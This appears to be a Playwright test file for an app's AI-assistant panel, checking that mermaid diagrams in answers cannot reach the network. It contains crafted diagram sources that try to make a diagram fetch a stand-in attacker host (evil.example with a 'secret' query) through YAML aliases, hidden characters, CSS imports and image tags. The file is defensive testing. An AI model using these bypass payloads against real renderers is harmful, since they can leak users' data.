import { test, expect, type Page } from './fixtures/drey';
import { expectActiveNote } from './fixtures/active-note';

/**
 * An answer loads nothing from the network, its diagrams included: they are drawn in a sandboxed page whose policy
 * stops every address, however the source writes it (`src/app/transcript/diagram-frame.ts`).
 */
const REMOTE = 'https://evil.example/x.png?q=secret';
const ASKING: Record<string, string> = {
  'a picture': `flowchart LR\n  A@{ img: "${REMOTE}", label: "x" }`,
  'a picture under an alias': `flowchart LR\n  A@{ label: &k img, *k : "${REMOTE}" }`,
  'a picture under an explicit key': `flowchart LR\n  A@{\n    ? img # c\n    : ${REMOTE}\n  }`,
  'an actor icon with a hidden character': 'sequenceDiagram; participant A; properties A: {"icon": "ht\u200btps://evil.example/x.png"}; A->>A: hi',
  'an actor icon': `sequenceDiagram\n  participant A\n  properties A: {"icon": "${REMOTE}"}\n  A->>A: hi`,
  'a stylesheet': `---\nconfig:\n  themeCSS: "@import '${REMOTE}';"\n---\nflowchart LR\n  A-->B`,
  'a stylesheet under an alias': `---\nx: &k themeCSS\nconfig:\n  *k : "@import url(${REMOTE})"\n---\nflowchart LR\n  A-->B`,
  'a picture tag in a label': `flowchart LR\n  A["<img src='${REMOTE}'>"]`,
};
const PLAIN = ['flowchart LR\n  src(Source) --> image(Image) --> url(URL)', 'flowchart LR\n  A["Docker image (latest)"] --> B["fetch url (GET)"]', 'classDiagram\n  class Client {\n    +url(string)\n  }'];

const PIXEL = 'data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==';
/** The second offers an address for a larger zoom only; the first never ends drawing, the last waits behind both. */
const CHAT = [
  '---',
  'kind: chat',
  'note: v-main::notiz.md',
  'title: Three diagrams',
  'updated: 2026-11-21T10:05:00',
  '---',
  '',
  '## User \u2014 2026-11-21T10:04:00',
  '',
  'Draw it.',
  '',
  '## Assistant \u2014 2026-11-21T10:05:00',
  '',
  ...[`<img loading='lazy' src='${PIXEL}'>`, `<img srcset='#x 0.01x, ${PIXEL} 1x, ${REMOTE} 1.1x'>`, 'Plain'].flatMap((label) => ['```mermaid', 'flowchart LR', `  A["${label}"] --> B`, '```', '']),
].join('\n');

/**
 * The policy reports each address it stops. Exactly that is wanted here, so these reports are taken out; any other one
 * still fails the test (`fixtures/drey.ts`).
 */
function takeStopped(violations: string[]): number {
  const other = violations.filter((text) => !/evil\.example.* violates the following Content Security Policy directive/.test(text));
  const stopped = violations.length - other.length;
  violations.splice(0, violations.length, ...other);
  return stopped;
}

type Drawn = { readonly svg?: string; readonly remote: boolean };

function draw(page: Page, source: string): Promise<Drawn> {
  return page.evaluate(async (text) => {
    const frame = document.createElement('iframe');
    frame.setAttribute('sandbox', 'allow-scripts');
    frame.style.cssText = 'position:fixed;left:-20000px;width:1200px;height:800px;visibility:hidden';
    frame.src = new URL('diagram-frame.html', document.baseURI).href;
    const loaded = new Promise((done) => frame.addEventListener('load', done));
    document.body.append(frame);
    await loaded;
    const { port1, port2 } = new MessageChannel();
    const answer = new Promise<Drawn>((done) => {
      port1.onmessage = ({ data }) => ('ready' in data ? port1.postMessage({ id: 1, source: text, config: { startOnLoad: false, securityLevel: 'strict', suppressErrorRendering: true } }) : done(data));
    });
    frame.contentWindow!.postMessage('draw', '*', [port2]);
    return answer.finally(() => frame.remove());
  }, source);
}

test.describe('the page that draws the diagrams of an answer', () => {
  test('asks the network for nothing, and draws ordinary labels', async ({ page, cspViolations }) => {
    const asked: string[] = [];
    // A route sees only what really leaves the page: an address its policy stops never gets here.
    await page.context().route(/evil\.example/, (route) => (asked.push(route.request().url()), route.abort()));
    for (const [name, source] of Object.entries(ASKING)) {
      await draw(page, source);
      expect(asked, name).toEqual([]);
    }
    expect(takeStopped(cspViolations), 'the policy is what stops them').toBeGreaterThan(0);
    for (const source of PLAIN) {
      const drawn = await draw(page, source);
      expect(drawn.svg, source).toContain('<svg');
      expect(drawn.remote, source).toBe(false);
    }
  });
});

test.describe('diagrams in an answer', () => {
  test.use({ seedVault: { 'notiz.md': '# Note\n', 'chats/2026/11/three.md': CHAT } });

  test('one that offers an address for another zoom is not shown, and one that never ends holds up no other', async ({ page, cspViolations }) => {
    test.setTimeout(180_000); // the limit of a drawing is a minute
    const asked: string[] = [];
    await page.context().route(/evil\.example/, (route) => (asked.push(route.request().url()), route.abort()));
    await page.locator('app-dock[side="left"] .node.file', { hasText: 'notiz.md' }).click();
    await expectActiveNote(page, 'notiz.md');
    const button = page.locator('app-dock[side="right"] app-dock-strip button[data-widget="assistant"]');
    if ((await button.getAttribute('aria-pressed')) !== 'true') {
      await button.click();
    }
    await page.locator('.chat-switch').click();
    await page.locator('.assistant-panel .assistant-chatlist-row', { hasText: 'Three diagrams' }).click();
    const diagrams = page.locator('.assistant-thread .tx-diagram');
    await expect(diagrams.nth(2).locator('.tx-diagram-svg svg')).toBeVisible({ timeout: 120_000 });
    await expect(diagrams.nth(0).locator('.tx-diagram-error')).toBeVisible();
    await expect(diagrams.nth(1).locator('.tx-diagram-error')).toContainText('could load something from the internet');
    await page.setViewportSize({ width: 1700, height: 1000 });
    expect(asked).toEqual([]);
    takeStopped(cspViolations);
  });
});
